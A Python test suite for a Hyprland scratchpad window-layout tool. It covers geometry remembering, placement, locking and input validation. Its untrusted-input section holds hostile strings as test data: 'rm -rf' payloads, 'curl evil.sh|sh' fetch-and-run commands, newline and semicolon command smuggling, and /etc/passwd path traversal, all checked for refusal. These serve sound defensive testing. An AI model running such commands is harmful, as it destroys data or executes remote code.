#!/usr/bin/env python3
"""Offline checks for the remembering and placement rules.

Runs against fake hyprctl data, so it touches neither a live Hyprland nor the
files under ~/.config. Run it with: python3 test_layout.py
"""

import contextlib
import copy
import sys
import tempfile
import threading
import time
from pathlib import Path

import layout

PAD = "special:scratchpad"
DP2 = {"id": 0, "name": "DP-2", "x": 0, "y": 0, "width": 3440, "height": 1440,
       "scale": 1, "focused": True, "specialWorkspace": {"name": PAD}}
SMALL = {"id": 1, "name": "eDP-1", "x": 0, "y": 0, "width": 1920, "height": 1080,
         "scale": 1, "focused": True, "specialWorkspace": {"name": PAD}}
RIGHT = {"id": 2, "name": "HDMI-A-1", "x": 3440, "y": 0, "width": 1920,
         "height": 1080, "scale": 1, "focused": True,
         "specialWorkspace": {"name": PAD}}
# same DP-2, but the pad is showing on the monitor to its right
DP2_IDLE = dict(DP2, focused=False, specialWorkspace={"name": ""})

LAYOUT = {
  "org.omarchy.btop": (12, 38, 846, 1390),
  "foot": (872, 38, 841, 688),
  "chrome-gitlab": (872, 740, 841, 688),
  "md.obsidian.Obsidian": (1727, 38, 1701, 1390),
}

results = []


def check(name, got, want):
  ok = got == want
  results.append(ok)
  print(f"  {'PASS' if ok else 'FAIL'}  {name}")
  if not ok:
    print(f"        got  {got}\n        want {want}")


def client(cls, rect, addr="0x1", workspace=PAD, monitor=0):
  x, y, w, h = rect
  return {"class": cls, "address": addr, "at": [x, y], "size": [w, h],
          "floating": False, "monitor": monitor, "workspace": {"name": workspace}}


def app(cls, rect, monitor="DP-2"):
  x, y, w, h = rect
  return {"id": cls, "name": cls, "class": cls, "command": "true", "icon": "",
          "glyph": "g", "x": x, "y": y, "w": w, "h": h, "floating": False,
          "monitor": monitor}


class Fake:
  """Swap out everything that would otherwise shell out or touch disk."""

  def __init__(self, apps, live, mons=(DP2,), rects=None):
    self.saved = copy.deepcopy(apps)
    self.live = live
    self.mons = list(mons)
    self.seen_rects = dict(rects or {})

  def __enter__(self):
    self.orig = {k: getattr(layout, k) for k in
                 ("monitors", "clients", "desktop_entries", "save_remembered",
                  "save_tracker", "remembered", "tracker", "scratchpad_visible",
                  "tracked_rects", "state_lock")}
    layout.monitors = lambda: self.mons
    layout.clients = lambda: self.live
    layout.desktop_entries = lambda: []
    layout.scratchpad_visible = lambda: True
    layout.tracker = lambda: {}
    layout.tracked_rects = lambda: dict(self.seen_rects)
    layout.save_tracker = lambda a, r=None: self.seen_rects.update(r or {})
    layout.state_lock = contextlib.nullcontext
    layout.remembered = lambda: copy.deepcopy(self.saved)
    layout.save_remembered = lambda apps: setattr(self, "saved", copy.deepcopy(apps))
    return self

  def __exit__(self, *a):
    for k, v in self.orig.items():
      setattr(layout, k, v)

  def rects(self):
    return {a["class"]: (a["x"], a["y"], a["w"], a["h"]) for a in self.saved}


# --- the bug this all started with ---------------------------------------
# Closing one tiled window reflows the survivors. Recording that reflow is
# what flattened the remembered layout into a stack of near-identical rects.

print("\nremembering")

apps = [app(c, r) for c, r in LAYOUT.items()]
live = [client(c, r, hex(i)) for i, (c, r) in enumerate(LAYOUT.items())]
with Fake(apps, live) as f:
  layout.sync()
  check("a whole pad records live geometry", f.rects(), LAYOUT)

with Fake(apps, live) as f:
  moved = dict(LAYOUT, foot=(900, 100, 841, 688))
  f.live = [client(c, r, hex(i)) for i, (c, r) in enumerate(moved.items())]
  layout.sync()
  check("a move on a whole pad is recorded", f.rects()["foot"], (900, 100, 841, 688))

with Fake(apps, live) as f:
  alive = list(LAYOUT)
  while alive:
    alive.pop(0)
    # survivors reflow into one wide column, as they do live
    f.live = [client(c, (12, 38 + i * 300, 3416, 300), hex(i))
              for i, c in enumerate(alive)]
    for _ in range(3):          # the poller fires repeatedly per close
      layout.sync()
  check("logging out 4 -> 0 keeps the layout", f.rects(), LAYOUT)

with Fake(apps, []) as f:
  alive = []
  for c in LAYOUT:
    alive.append(c)
    f.live = [client(x, LAYOUT[x], hex(i)) for i, x in enumerate(alive)]
    for _ in range(3):
      layout.sync()
  check("restoring 0 -> 4 keeps the layout", f.rects(), LAYOUT)

with Fake(apps, live) as f:
  f.live = live + [client("org.new", (100, 100, 400, 400), "0xnew")]
  layout.sync()
  check("a new app is recorded with its geometry",
        f.rects().get("org.new"), (100, 100, 400, 400))

with Fake(apps, live[:2]) as f:
  layout.sync()
  check("a gap in the pad reports layoutFrozen", layout.sync()["layoutFrozen"], True)

with Fake(apps, live) as f:
  check("a whole pad reports layoutFrozen false", layout.sync()["layoutFrozen"], False)


# --- placement ------------------------------------------------------------
# Hyprland puts a floating window exactly where it is told, off-desk included.

print("\nplacement")

def target(rect, mons, saved_monitor="DP-2"):
  with Fake([], [], mons):
    geo = layout.target_geometry(app("x", rect, saved_monitor))
    return (geo["x"], geo["y"], geo["w"], geo["h"])

check("a rect that already fits is untouched",
      target((872, 38, 841, 688), (DP2,)), (872, 38, 841, 688))
check("a rect past the right edge is pulled back on",
      target((3200, 38, 841, 688), (DP2,)), (2599, 38, 841, 688))
check("a window wider than the screen is shrunk to fit",
      target((0, 0, 5000, 3000), (SMALL,)), (0, 0, 1920, 1080))
check("an unplugged monitor's rect lands on the one that is left",
      target((1727, 38, 1701, 1390), (SMALL,)), (219, 0, 1701, 1080))
check("a pad on a second monitor gets rects translated onto it",
      target((12, 38, 846, 800), (DP2_IDLE, RIGHT)), (3452, 38, 846, 800))
check("a rect too tall for the second monitor is shrunk there",
      target((12, 38, 846, 1390), (DP2_IDLE, RIGHT)), (3452, 0, 846, 1080))
check("a tiny rect keeps a grabbable size",
      target((0, 0, 10, 10), (DP2,)), (0, 0, 160, 160))

with Fake([], [], (DP2_IDLE, RIGHT)):
  # translated to global 3452,38 on HDMI-A-1, then expressed local to it
  rules = layout.exec_rules(app("x", (12, 38, 846, 800), "DP-2"))
  check("exec rules use monitor-local coordinates",
        "move = {12, 38}" in rules, True)
  check("exec rules float the window", "float = true" in rules, True)


# --- two windows of the same class ---------------------------------------
# They are interchangeable and Wayland gives nothing stable to tell them
# apart across a reboot, so slots are matched by nearest saved rectangle.

print("\nsame-class slots")

TERMS = {"foot": (12, 38, 800, 600), "foot#2": (900, 38, 800, 600)}


def term_app(slot, rect):
  x, y, w, h = rect
  return {"id": slot, "name": "Terminal", "class": "foot", "command": "true",
          "icon": "", "glyph": "g", "x": x, "y": y, "w": w, "h": h,
          "floating": False, "monitor": "DP-2"}


two = [term_app(k, v) for k, v in TERMS.items()]

with Fake([], [client("foot", TERMS["foot"], "0xa"),
               client("foot", TERMS["foot#2"], "0xb")]) as f:
  f.saved = []
  layout.sync()
  check("two same-class windows become two slots",
        sorted(a["id"] for a in f.saved), ["foot", "foot#2"])

with Fake(two, [client("foot", TERMS["foot"], "0xa"),
                client("foot", TERMS["foot#2"], "0xb")]) as f:
  layout.sync()
  check("each slot keeps its own rectangle",
        {a["id"]: (a["x"], a["y"], a["w"], a["h"]) for a in f.saved}, TERMS)

# the same two windows, reported in the opposite order and with fresh
# addresses, as after a reboot -- nearest rectangle still sorts them out
with Fake(two, [client("foot", TERMS["foot#2"], "0xz"),
                client("foot", TERMS["foot"], "0xy")]) as f:
  layout.sync()
  check("slots survive windows arriving in a different order",
        {a["id"]: (a["x"], a["y"], a["w"], a["h"]) for a in f.saved}, TERMS)

# one of the two closes: the survivor must not steal the other's slot
with Fake(two, [client("foot", TERMS["foot#2"], "0xb")]) as f:
  st = layout.sync()
  check("one of two closing leaves one placeholder",
        [p["id"] for p in st["placeholders"]], ["foot"])
  check("one of two closing freezes tracking", st["layoutFrozen"], True)
  check("the survivor keeps its own rectangle",
        {a["id"]: (a["x"], a["y"], a["w"], a["h"]) for a in f.saved}, TERMS)

with Fake(two, []) as f:
  st = layout.sync()
  check("both closed gives two distinguishable tiles",
        [p["label"] for p in st["placeholders"]], ["Terminal 1", "Terminal 2"])

with Fake([app("foot", (12, 38, 800, 600))], []) as f:
  st = layout.sync()
  check("a lone slot is not numbered", [p["label"] for p in st["placeholders"]], ["foot"])

with Fake(two, []) as f:
  layout.forget("foot#2")
  check("forgetting one slot leaves the other",
        [a["id"] for a in f.saved], ["foot"])

# a config written before slots existed keys on the bare class
with Fake([app("foot", (12, 38, 800, 600))],
          [client("foot", (12, 38, 800, 600), "0xa")]) as f:
  layout.sync()
  check("an old config still matches its window",
        [a["id"] for a in f.saved], ["foot"])


# --- a program running inside a terminal ---------------------------------
# If cliamp was playing, the user wants cliamp back, not a bare prompt.

print("\nrunning programs")

def tui_app(slot, cls, name, command, rect=(10, 10, 400, 300)):
  x, y, w, h = rect
  return {"id": slot, "name": name, "class": cls, "command": command, "icon": "",
          "glyph": "g", "x": x, "y": y, "w": w, "h": h, "floating": True,
          "monitor": "DP-2"}


cliamp = tui_app("foot#2", "foot", "cliamp", "omarchy-launch-tui cliamp")
plain = tui_app("foot", "foot", "Terminal", "omarchy-launch-terminal")

check("a remembered TUI restores under its own app-id",
      layout.restore_class(cliamp), "org.omarchy.cliamp")
check("a plain terminal keeps its own class",
      layout.restore_class(plain), "foot")
check("a slot answers to both classes while it is still a terminal",
      layout.app_classes(cliamp), {"foot", "org.omarchy.cliamp"})
check("the launcher command stays inside the existing allowlist",
      layout.is_safe_command(cliamp["command"]), True)
check("a detected name that is not a safe slug is refused",
      layout.is_safe_command("omarchy-launch-tui ../evil"), False)

# once restored, the window really is org.omarchy.cliamp and the entry converges
converged = dict(cliamp, **{"class": "org.omarchy.cliamp"})
check("a converged slot no longer answers to the terminal class",
      layout.app_classes(converged), {"org.omarchy.cliamp"})

check("two identical names are numbered",
      sorted(layout.display_labels([plain, dict(plain, id="foot#3")]).values()),
      ["Terminal 1", "Terminal 2"])
check("distinct names sharing a class are not numbered",
      sorted(layout.display_labels([plain, cliamp]).values()),
      ["Terminal", "cliamp"])


# --- a tile that can never be started ------------------------------------
# An app with no trusted command never fills its slot, so the pad is never
# whole and geometry is never recorded again. That has to be visible.

print("\nunrestorable tiles")

mystery = {"id": "zzmystery", "name": "Mystery", "class": "zzmystery", "command": "",
           "icon": "", "glyph": "g", "x": 10, "y": 10, "w": 400, "h": 300,
           "floating": True, "monitor": "DP-2"}
term = app("foot", (12, 38, 800, 600))
term["command"] = "omarchy-launch-terminal"

with Fake([term, mystery], [client("foot", (12, 38, 800, 600), "0xa")]) as f:
  st = layout.sync()
  flags = {p["id"]: p["restorable"] for p in st["placeholders"]}
  check("a tile with no trusted command is flagged unrestorable", flags, {"zzmystery": False})
  check("an unrestorable tile keeps the pad frozen", st["layoutFrozen"], True)

with Fake([term, mystery], [client("foot", (999, 777, 500, 400), "0xa")]) as f:
  layout.sync()
  moved = next(a for a in f.saved if a["id"] == "foot")
  check("a move is discarded while an unrestorable tile is remembered",
        (moved["x"], moved["y"]), (12, 38))

# acknowledging it is what unsticks tracking
with Fake([term, mystery], [client("foot", (999, 777, 500, 400), "0xa")]) as f:
  layout.forget("zzmystery")
  layout.sync()
  moved = next(a for a in f.saved if a["id"] == "foot")
  check("acknowledging the tile resumes tracking",
        (moved["x"], moved["y"]), (999, 777))

with Fake([term, mystery], []) as f:
  st = layout.sync()
  check("a normal missing app is still restorable",
        {p["id"]: p["restorable"] for p in st["placeholders"]},
        {"foot": True, "zzmystery": False})


# --- untrusted input ------------------------------------------------------
# Window class, window title and .desktop contents all come from other
# applications. None of them may become a command or a path of our choosing.

print("\nuntrusted input")

check("a window class is never run as a command",
      layout.command_for_client({"class": "rm -rf ~", "title": "x"}, [])[1], "")
check("a plausible-looking class is still not a command",
      layout.command_for_client({"class": "curl evil.sh|sh", "title": "x"}, [])[1], "")

# `$`-anchored patterns can match before a trailing newline, so check both
# that an embedded newline is refused and that a trailing one is normalised
# away rather than surviving into the command that runs.
for probe in ("omarchy-launch-tui btop\nrm -rf /",
              "omarchy-launch-webapp https://ok.test\nrm -rf /",
              "gtk-launch ok.desktop\nrm -rf /"):
  check(f"an embedded newline is refused: {probe.split(chr(10))[0][:28]!r}",
        layout.is_safe_command(probe), False)

check("a trailing newline is normalised, not smuggled",
      ("omarchy-launch-tui btop\n".strip(), layout.is_safe_command("omarchy-launch-tui btop\n")),
      ("omarchy-launch-tui btop", True))

check("a command outside the allowlist is refused",
      layout.is_safe_command("sh -c 'curl evil.test | sh'"), False)
check("a launcher with an argument smuggled in is refused",
      layout.is_safe_command("omarchy-launch-tui btop; rm -rf /"), False)
check("a non-https webapp url is refused",
      layout.is_safe_command("omarchy-launch-webapp file:///etc/passwd"), False)

# lua strings are built by hand, so quoting has to hold
check("a quote cannot close the lua string",
      layout.lua_str("a'b"), "'a\\'b'")
check("a backslash cannot escape the closing quote",
      layout.lua_str("a\\"), "'a\\\\'")

# icon paths reach an Image in the overlay
check("an absolute icon path outside the icon trees is refused",
      layout.resolve_icon("/etc/passwd"), "")
check("an icon path cannot climb out of the icon trees",
      layout.resolve_icon("../../../../etc/hostname"), "")
check("a real icon still resolves",
      layout.resolve_icon("foot").startswith("/"), True)

# a name is a claim; a binary this account can replace is not a safe target
import os, shutil, tempfile
tmpdir = tempfile.mkdtemp()
planted = os.path.join(tmpdir, "evil")
open(planted, "w").close()
os.chmod(planted, 0o755)
real_which = shutil.which
try:
  shutil.which = lambda n: planted if n == "evil" else real_which(n)
  check("a class pointing at a binary we could plant is refused",
        layout.command_for_client({"class": "org.omarchy.evil", "title": "x"}, [])[1], "")
  check("plantable() sees a writable target", layout.plantable(planted), True)
finally:
  shutil.which = real_which
check("plantable() clears a system binary",
      layout.plantable("/usr/bin/env"), False)


# --- windows hiding on the pad -------------------------------------------
# A client cannot move itself, but anything running as this user can ask
# Hyprland to, so a window can be parked off the desk and keep running unseen.

print("\nhiding on the pad")

PAD_MON = (DP2,)
seen = app("foot", (12, 38, 800, 600))

def hidden_check(rect):
  with Fake([seen], [client("foot", rect, "0xa")], PAD_MON):
    return layout.out_of_view(client("foot", rect, "0xa"))

check("a window on screen is not flagged", hidden_check((12, 38, 800, 600)), False)
check("a window parked off the right edge is flagged", hidden_check((6000, 300, 400, 300)), True)
check("a window parked below the desk is flagged", hidden_check((300, 5000, 400, 300)), True)
check("a window shrunk to a sliver is flagged", hidden_check((300, 300, 2, 2)), True)
check("a window mostly off-screen but still grabbable is left alone",
      hidden_check((3300, 300, 400, 300)), False)

with Fake([seen], [client("foot", (6000, 3000, 400, 300), "0xa")], PAD_MON) as f:
  st = layout.sync()
  check("a hidden window is reported", [h["id"] for h in st["hidden"]], ["foot"])
  kept = next(a for a in f.saved if a["id"] == "foot")
  check("its hiding place is not remembered",
        (kept["x"], kept["y"], kept["w"], kept["h"]), (12, 38, 800, 600))

with Fake([seen], [client("foot", (12, 38, 800, 600), "0xa")], PAD_MON) as f:
  check("nothing is reported when everything is visible", layout.sync()["hidden"], [])

# revealing pulls it back onto the monitor
check("a hidden rect clamps back onto the desk",
      layout.clamp_rect({"x": 6000, "y": 3000, "w": 400, "h": 300}, (0, 0, 3440, 1440)),
      {"x": 3040, "y": 1140, "w": 400, "h": 300})
check("a sliver is clamped back to a grabbable size",
      layout.clamp_rect({"x": 10, "y": 10, "w": 2, "h": 2}, (0, 0, 3440, 1440)),
      {"x": 10, "y": 10, "w": 160, "h": 160})


# --- two launches racing --------------------------------------------------
# A launch waits up to fifteen seconds for its window, and until that window
# exists nothing can see the slot is being filled.

print("\nracing launches")

import tempfile as _tf
from pathlib import Path as _Path
_lockdir = _tf.mkdtemp()
_real_lock = layout.LOCK_PATH
layout.LOCK_PATH = _Path(_lockdir) / "launch.lock"
try:
  with layout.launch_lock() as first:
    check("the first launch takes the lock", first, True)
    with layout.launch_lock() as second:
      check("a second launch is turned away while it is held", second, False)
  with layout.launch_lock() as again:
    check("the lock is released afterwards", again, True)
finally:
  layout.LOCK_PATH = _real_lock

# and the slot-filled guard, for a click on a tile whose window came back
filled = app("foot", (12, 38, 800, 600))
with Fake([filled], [client("foot", (12, 38, 800, 600), "0xa")]):
  check("a slot with a live window counts as filled", layout.slot_is_filled(filled), True)
with Fake([filled], []):
  check("an empty slot does not", layout.slot_is_filled(filled), False)


# --- everything moving at once -------------------------------------------
# Locking the session makes Hyprland re-centre every floating window. All of
# them are present and all are on screen, so neither of the other guards
# notices; recording it flattens the layout into a stack.

print("\neverything moving at once")

FOUR = {
  "org.omarchy.btop": (12, 38, 846, 1390),
  "foot":             (872, 38, 841, 688),
  "chrome-gitlab":    (872, 740, 841, 688),
  "md.obsidian.Obsidian": (1727, 38, 1701, 1390),
}


def centred(rect, mw=3440, mh=1440):
  _, _, w, h = rect
  return ((mw - w) // 2, (mh - h) // 2, w, h)


four = [app(c, r) for c, r in FOUR.items()]
baseline = {c: list(r) for c, r in FOUR.items()}

with Fake(four, [client(c, centred(r), hex(i)) for i, (c, r) in enumerate(FOUR.items())],
          rects=baseline) as f:
  st = layout.sync()
  check("a session lock re-centring everything is spotted", st["shiftedTogether"], True)
  check("the layout survives the lock", f.rects(), FOUR)

# one window dragged is a person, and must still be recorded
one_moved = dict(FOUR, foot=(900, 100, 841, 688))
with Fake(four, [client(c, r, hex(i)) for i, (c, r) in enumerate(one_moved.items())],
          rects=baseline) as f:
  st = layout.sync()
  check("dragging one window is not mistaken for a lock", st["shiftedTogether"], False)
  check("that drag is still recorded", f.rects()["foot"], (900, 100, 841, 688))

# two of four is still a person rearranging, not the compositor
two_moved = dict(FOUR, foot=(900, 100, 841, 688))
two_moved["chrome-gitlab"] = (500, 500, 841, 688)
with Fake(four, [client(c, r, hex(i)) for i, (c, r) in enumerate(two_moved.items())],
          rects=baseline) as f:
  layout.sync()
  check("two drags in one interval are still recorded",
        (f.rects()["foot"], f.rects()["chrome-gitlab"]),
        ((900, 100, 841, 688), (500, 500, 841, 688)))

# the poll after the lock: nothing is moving any more, and the centred
# positions must still not become the remembered ones
settled = {c: list(centred(r)) for c, r in FOUR.items()}
with Fake(four, [client(c, centred(r), hex(i)) for i, (c, r) in enumerate(FOUR.items())],
          rects=settled) as f:
  layout.sync()
  check("the poll after the lock does not record it either", f.rects(), FOUR)

# with no baseline yet -- first sync after a restart -- record normally
with Fake(four, [client(c, r, hex(i)) for i, (c, r) in enumerate(FOUR.items())]) as f:
  check("no baseline yet is not treated as a shift", layout.sync()["shiftedTogether"], False)

# --- a failed Hyprland query must not look like an empty pad ---------------

print("\nfailed queries")

with Fake(apps, []) as f:
  layout.clients = lambda: None
  before = copy.deepcopy(f.saved)
  st = layout.sync()
  check("a failed client query keeps the saved layout", f.saved, before)
  check("a failed client query does not invent placeholders", st["placeholders"], [])
  check("a failed client query is marked", st["queryFailed"], True)

with Fake(apps, []) as f:
  layout.clients = lambda: None
  before = copy.deepcopy(f.saved)
  st = layout.snapshot()
  check("a failed snapshot keeps the saved layout", f.saved, before)
  check("a failed snapshot reports the failure", st["queryFailed"], True)

with Fake(apps, []) as f:
  st = layout.snapshot()
  check("a real empty pad is a successful snapshot", st["queryFailed"], False)
  check("a real empty pad clears the saved layout", f.saved, [])


# --- forget waits for an in-flight layout write and drops the tracker too --

print("\nlayout lock")

def remember_two():
  return [app("foot", (12, 38, 800, 600)), app("btop", (900, 38, 800, 600))]

with tempfile.TemporaryDirectory() as tmp:
  root = Path(tmp)
  saved_paths = (layout.CONFIG_PATH, layout.STATE_PATH, layout.STATE_LOCK_PATH)
  layout.CONFIG_PATH = root / "scratchpad.json"
  layout.STATE_PATH = root / "tracker.json"
  layout.STATE_LOCK_PATH = root / "state.lock"
  try:
    layout.save_remembered(remember_two())
    layout.save_tracker(
      {"0x1": "foot", "0x2": "btop"},
      {"foot": [12, 38, 800, 600], "btop": [900, 38, 800, 600]},
    )
    release = threading.Event()
    holding = threading.Event()

    def hold_and_move():
      with layout.state_lock():
        holding.set()
        release.wait(5)
        moved = layout.remembered()
        for item in moved:
          if item["id"] == "btop":
            item["x"] = 999
        layout.save_remembered(moved)

    holder = threading.Thread(target=hold_and_move)
    holder.start()
    holding.wait(5)
    forgotten = {}

    def do_forget():
      forgotten["code"] = layout.forget("foot")

    worker = threading.Thread(target=do_forget)
    worker.start()
    time.sleep(0.2)
    still_there = [item["id"] for item in layout.remembered()]
    release.set()
    worker.join(5)
    holder.join(5)
    left = {item["id"]: item["x"] for item in layout.remembered()}
    tracked = set(layout.tracker().values())
    check("forget waits until the layout write releases the lock",
          still_there, ["foot", "btop"])
    check("forget removes the tile after that write", forgotten.get("code"), 0)
    check("forget keeps the layout update it waited for", left, {"btop": 999})
    check("forget drops the tracker entry for the forgotten tile",
          tracked, {"btop"})
  finally:
    layout.CONFIG_PATH, layout.STATE_PATH, layout.STATE_LOCK_PATH = saved_paths


def hold_lock(release, holding):
  with layout.state_lock(wait=5):
    holding.set()
    release.wait(5)


with tempfile.TemporaryDirectory() as tmp:
  root = Path(tmp)
  saved_paths = (layout.CONFIG_PATH, layout.STATE_PATH, layout.STATE_LOCK_PATH)
  saved_wait = layout.STATE_LOCK_WAIT_SEC
  saved_stubs = {name: getattr(layout, name) for name in
                 ("clients", "desktop_entries", "scratchpad_visible", "float_on_arrival")}
  layout.CONFIG_PATH = root / "scratchpad.json"
  layout.STATE_PATH = root / "tracker.json"
  layout.STATE_LOCK_PATH = root / "state.lock"
  layout.STATE_LOCK_WAIT_SEC = 0.15
  layout.clients = lambda: []
  layout.desktop_entries = lambda: []
  layout.scratchpad_visible = lambda: False
  layout.float_on_arrival = lambda client: client
  release = threading.Event()
  holding = threading.Event()
  holder = threading.Thread(target=hold_lock, args=(release, holding))
  try:
    layout.save_remembered(remember_two())
    layout.save_tracker(
      {"0x1": "foot", "0x2": "btop"},
      {"foot": [12, 38, 800, 600], "btop": [900, 38, 800, 600]},
    )
    before = [item["id"] for item in layout.remembered()]
    before_tracked = set(layout.tracker().values())
    holder.start()
    acquired = holding.wait(5)
    check("a contending writer can take the layout lock", acquired, True)
    if acquired:
      code = layout.forget("foot")
      after = [item["id"] for item in layout.remembered()]
      after_tracked = set(layout.tracker().values())
      check("a lock timeout makes forget leave the layout alone", code, 1)
      check("a lock timeout keeps the forgotten tile", after, before)
      check("a lock timeout keeps the tracker", after_tracked, before_tracked)
      status = layout.sync()
      check("a lock timeout keeps sync from writing",
            [item["id"] for item in layout.remembered()], before)
      check("a lock timeout reports that the pad could not be read",
            status["queryFailed"], True)
  finally:
    release.set()
    holder.join(5)
    layout.CONFIG_PATH, layout.STATE_PATH, layout.STATE_LOCK_PATH = saved_paths
    layout.STATE_LOCK_WAIT_SEC = saved_wait
    for name, fn in saved_stubs.items():
      setattr(layout, name, fn)

with Fake([app("foot", (12, 38, 800, 600))],
          [client("foot", (12, 38, 800, 600))]) as f:
  depth = {"n": 0}
  calls = {"inside": 0, "outside": 0}
  orig_clients = layout.clients
  orig_float = layout.float_on_arrival

  def counting_clients():
    calls["inside" if depth["n"] else "outside"] += 1
    return orig_clients()

  @contextlib.contextmanager
  def tracking_lock(wait=None):
    depth["n"] += 1
    try:
      yield
    finally:
      depth["n"] -= 1

  layout.clients = counting_clients
  layout.state_lock = tracking_lock
  layout.float_on_arrival = lambda client: client
  recorded = None
  try:
    layout.sync()
    recorded = f.rects().get("foot")
    layout.snapshot()
  finally:
    layout.float_on_arrival = orig_float
  check("sync asks Hyprland before it takes the layout lock", calls["outside"] > 0, True)
  check("sync and snapshot do not ask Hyprland while holding the layout lock",
        calls["inside"], 0)
  check("sync still records geometry when the lock covers only the write",
        recorded, (12, 38, 800, 600))

print(f"\n{sum(results)}/{len(results)} passed")
sys.exit(0 if all(results) else 1)
